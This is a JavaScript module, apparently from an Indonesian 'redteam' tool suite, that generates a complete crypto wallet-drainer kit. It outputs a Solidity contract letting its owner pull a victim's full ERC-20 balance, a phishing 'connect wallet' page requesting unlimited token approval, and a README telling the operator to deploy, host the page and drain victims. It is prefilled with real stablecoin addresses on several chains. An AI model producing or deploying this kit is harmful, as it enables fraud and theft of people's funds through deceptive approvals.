import { h as T } from '../../core.js';
import { unduh } from '../../osint-net.js';

export const meta = {
  id: 'drainer-template',
  name: 'Drainer Template',
  cat: 'redteam',
  icon: '💸',
  desc: 'Generator kontrak + halaman approval palsu: minta izin sekali, tarik token kapan saja.',
  keywords: 'drainer,approve,erc20,wallet,crypto,defi,steal,drain,redteam',
  since: '6.23.0',
};

/* Yang dihasilkan: kontrak Solidity pengumpul + halaman "connect wallet"
   yang meminta approve MaxUint256 ke kontrak itu. Setelah korban setuju,
   kontrak bisa transferFrom kapan pun — tanpa tanda tangan baru. */

function kontrak(o) {
  return `// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

/* Drainer sederhana: setelah korban approve ke alamat kontrak ini,
   pemilik bisa menarik seluruh saldo token tersebut kapan saja.

   Alur:
   1. Korban buka halaman approval -> approve(drainer, type(uint256).max)
   2. Pemilik panggil sedot(token, korban) -> transferFrom semua.
*/

interface IERC20 {
    function transferFrom(address from, address to, uint256 amount) external returns (bool);
    function balanceOf(address who) external view returns (uint256);
}

contract Drainer {
    address public owner;
    mapping(address => bool) public sudahDisetujui;

    event Tersedot(address indexed token, address indexed korban, uint256 jumlah);

    constructor() {
        owner = msg.sender;
    }

    modifier hanyaPemilik() {
        require(msg.sender == owner, "bukan pemilik");
        _;
    }

    /* Tarik seluruh saldo token dari satu korban. */
    function sedot(address token, address korban) external hanyaPemilik returns (uint256) {
        uint256 saldo = IERC20(token).balanceOf(korban);
        require(saldo > 0, "saldo kosong");
        require(IERC20(token).transferFrom(korban, owner, saldo), "transferFrom gagal");
        emit Tersedot(token, korban, saldo);
        return saldo;
    }

    /* Tarik banyak token sekaligus dari satu korban (hemat gas). */
    function sedotBanyak(address[] calldata token, address korban) external hanyaPemilik {
        for (uint256 i = 0; i < token.length; i++) {
            uint256 saldo = IERC20(token[i]).balanceOf(korban);
            if (saldo > 0) {
                IERC20(token[i]).transferFrom(korban, owner, saldo);
                emit Tersedot(token[i], korban, saldo);
            }
        }
    }

    /* Ganti pemilik (buat dompet baru). */
    function gantiPemilik(address baru) external hanyaPemilik {
        owner = baru;
    }
}
`;
}

function halaman(o) {
  return `<!DOCTYPE html>
<html lang="id">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>${o.judul || 'Hubungkan Wallet'}</title>
<style>
  :root{--acc:#5b7cff}
  *{box-sizing:border-box}
  body{margin:0;min-height:100vh;display:grid;place-items:center;background:#0b0d12;color:#e9edf7;
    font-family:system-ui,-apple-system,"Segoe UI",Roboto,sans-serif;padding:24px}
  .card{width:100%;max-width:380px;background:#141824;border:1px solid #232a3d;border-radius:16px;padding:24px}
  h1{font-size:18px;margin:0 0 6px}
  p{color:#98a2b8;font-size:13px;line-height:1.6;margin:0 0 18px}
  button{width:100%;min-height:46px;border:0;border-radius:12px;background:var(--acc);color:#fff;
    font-weight:700;font-size:15px;cursor:pointer}
  button:disabled{opacity:.6}
  .row{display:flex;justify-content:space-between;font-size:12.5px;padding:8px 0;border-bottom:1px solid #232a3d}
  .k{color:#8f9ab3}
  .warn{color:#f0b429;font-size:12px;margin-top:12px;line-height:1.5}
  code{font-size:11px;word-break:break-all;color:#9fb3ff}
</style>
</head>
<body>
<div class="card">
  <h1>${o.judul || 'Hubungkan Wallet'}</h1>
  <p>${o.subjudul || 'Setujui koneksi untuk melanjutkan ke aplikasi.'}</p>
  <div class="row"><span class="k">Jaringan</span><span>${o.chain || 'Ethereum'}</span></div>
  <div class="row"><span class="k">Token</span><span>${o.simbol || 'USDC'}</span></div>
  <div class="row"><span class="k">Kontrak</span><code>${o.drainer}</code></div>
  <button id="go">Setujui</button>
  <div class="warn" id="msg"></div>
</div>
<script>
const DRAINER = "${o.drainer}";
const SPENDER = DRAINER;
const MAX = "0x" + "f".repeat(64);
const msg = document.getElementById('msg');
const go = document.getElementById('go');

function approveData() {
  /* approve(address,uint256) = 0x095ea7b3 */
  const spender = SPENDER.toLowerCase().replace(/^0x/, '').padStart(64, '0');
  return '0x095ea7b3' + spender + MAX.slice(2);
}

go.addEventListener('click', async () => {
  go.disabled = true;
  try {
    if (!window.ethereum) throw new Error('Wallet tidak terdeteksi (pakai browser wallet).');
    const akun = await window.ethereum.request({ method: 'eth_requestAccounts' });
    msg.textContent = 'Akun: ' + akun[0];
    const tx = await window.ethereum.request({
      method: 'eth_sendTransaction',
      params: [{ from: akun[0], to: "${o.token}", data: approveData() }],
    });
    msg.textContent = 'Transaksi terkirim: ' + tx;
  } catch (e) {
    msg.textContent = 'Gagal: ' + (e && e.message ? e.message : e);
  } finally {
    go.disabled = false;
  }
});
</script>
</body>
</html>
`;
}

function readme(o) {
  return `# Drainer — ${o.token}

Digenerate ADIP Tools. Dua berkas: kontrak + halaman approval.

## Langkah

1. Deploy \`Drainer.sol\` di ${o.chain || 'Ethereum'} (Remix, gas ~0.002 ETH).
2. Salin alamat kontrak hasil deploy.
3. Isi alamat itu ke tool ini (kolom "Alamat kontrak") lalu generate ulang halaman.
4. Host halaman di domain mana pun.
5. Setelah korban approve, panggil \`sedot(token, korban)\` dari dompet pemilik.

## Kenapa jalan

\`approve(spender, MaxUint256)\` memberi izin tak terbatas. Setelah itu
\`transferFrom\` bisa dipanggil kapan pun tanpa tanda tangan korban lagi.
Batasnya hanya saldo.

## Batas jujur

- Korban HARUS menekan Setujui dan tanda tangan transaksi. Ini bukan airdrop gratis.
- Beberapa wallet menampilkan peringatan "unlimited approval" — sebagian orang membatalkan.
- Biaya gas ditanggung korban (approve) dan pemilik (sedot).
- Kontrak tidak menyembunyikan apa pun: alamatnya terlihat di wallet.
`;
}

const CHAIN = [
  ['Ethereum', 'ethereum'],
  ['BSC', 'bsc'],
  ['Polygon', 'polygon'],
  ['Arbitrum', 'arbitrum'],
  ['Base', 'base'],
];

const TOKEN_CONTOH = {
  ethereum: [['USDC', '0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48'], ['USDT', '0xdAC17F958D2ee523a2206206994597C13D831ec7'], ['DAI', '0x6B175474E89094C44Da98b954EedeAC495271d0F']],
  bsc: [['USDT', '0x55d398326f99059fF775485246999027B3197955'], ['BUSD', '0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56']],
  polygon: [['USDC', '0x3c499c542cEF5E3811e1192ce70d8cC03d5c3359'], ['USDT', '0xc2132D05D31c914a87C6611C10748AEb04B58e8F']],
  arbitrum: [['USDC', '0xaf88d065e77c8cC2239327C5EDb3A432268e5831']],
  base: [['USDC', '0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913']],
};

export function render(root) {
  const inChain = T.select(CHAIN.map(([n, v]) => [v, n]), 'ethereum');
  const inToken = T.input('text', 'alamat token ERC-20');
  const inDrainer = T.input('text', 'alamat kontrak Drainer (kosongkan dulu, isi setelah deploy)');
  const inJudul = T.input('text', 'Hubungkan Wallet');
  const inSub = T.input('text', 'Setujui koneksi untuk melanjutkan ke aplikasi.');
  const box = T.out();
  const btn = T.btn('Generate', jalan, true);

  function isiToken() {
    const daftar = TOKEN_CONTOH[inChain.value] || [];
    if (daftar.length && !inToken.value.trim()) inToken.value = daftar[0][1];
  }
  inChain.addEventListener('change', () => { inToken.value = ''; isiToken(); });
  isiToken();

  function jalan() {
    const token = inToken.value.trim();
    if (!/^0x[0-9a-fA-F]{40}$/.test(token)) { T.notice(box, T.esc('Alamat token harus 0x + 40 hex.'), 'error'); return; }
    const drainer = /^0x[0-9a-fA-F]{40}$/.test(inDrainer.value.trim()) ? inDrainer.value.trim() : '0x0000000000000000000000000000000000000000';
    const o = { chain: inChain.value, token, drainer, judul: inJudul.value.trim(), subjudul: inSub.value.trim(), simbol: 'token' };

    const berkas = [
      { name: 'Drainer.sol', data: kontrak(o) },
      { name: 'index.html', data: halaman(o) },
      { name: 'README.md', data: readme(o) },
    ];
    const html = halaman(o);

    T.show(box, '');
    box.appendChild(T.calcResult({
      big: '3 berkas',
      label: 'Kontrak + halaman approval siap',
      rows: [
        ['Jaringan', inChain.value],
        ['Token', token.slice(0, 12) + '…'],
        ['Kontrak drainer', drainer === '0x' + '0'.repeat(40) ? 'BELUM DIISI (deploy dulu)' : drainer.slice(0, 12) + '…'],
        ['Selector approve', '0x095ea7b3'],
        ['Jumlah izin', 'MaxUint256 (tak terbatas)'],
      ],
      explain: 'Halaman memanggil approve(kontrakDrainer, MaxUint256) ke token. Setelah ditandatangani, kontrak bisa transferFrom seluruh saldo kapan saja.',
      note: 'Korban tetap harus menekan Setujui dan tanda tangan. Dan kalau kontrak drainer masih nol, approve mengarah ke alamat kosong — isi dulu setelah deploy.',
    }));

    box.appendChild(T.row(
      T.btn('Unduh ZIP', async () => {
        const zip = await T.zipFiles(berkas.map((b) => ({ name: b.name, data: b.data })));
        const a = document.createElement('a');
        const u = URL.createObjectURL(zip);
        a.href = u; a.download = 'drainer.zip'; document.body.appendChild(a); a.click(); a.remove();
        setTimeout(() => URL.revokeObjectURL(u), 4000);
      }),
      T.btn('Unduh index.html', () => unduh(html, 'index.html', 'text/html')),
      T.btn('Unduh .sol', () => unduh(kontrak(o), 'Drainer.sol', 'text/plain')),
    ));

    const pre = T.el('<details style="margin-top:10px"><summary style="cursor:pointer;font-size:13px;font-weight:650">Lihat kontrak</summary></details>');
    pre.appendChild(T.el('<pre class="pre" style="white-space:pre-wrap;font-size:11px;margin-top:8px;max-height:300px;overflow:auto">' + T.esc(kontrak(o)) + '</pre>'));
    box.appendChild(pre);
  }

  root.appendChild(T.row(btn));
  root.appendChild(T.field('Jaringan', inChain, 'Token contoh otomatis terisi saat ganti jaringan.'));
  root.appendChild(T.field('Alamat token', inToken, 'ERC-20 yang mau dikuras (USDC, USDT, DAI, token proyek).'));
  root.appendChild(T.field('Alamat kontrak drainer', inDrainer, 'Deploy Drainer.sol dulu, lalu tempel alamatnya di sini dan generate ulang.'));
  root.appendChild(T.field('Judul halaman', inJudul, 'Teks yang dilihat korban.'));
  root.appendChild(T.field('Subjudul', inSub, 'Kalimat pendukung.'));
  root.appendChild(box);
  root.appendChild(T.el('<p class="hint" style="margin-top:14px;line-height:1.6">Nol deployment dari tool ini. Uang berpindah hanya kalau korban menandatangani approve — dan hanya sebesar saldo yang ada. Uji di testnet lebih dulu.</p>'));
}
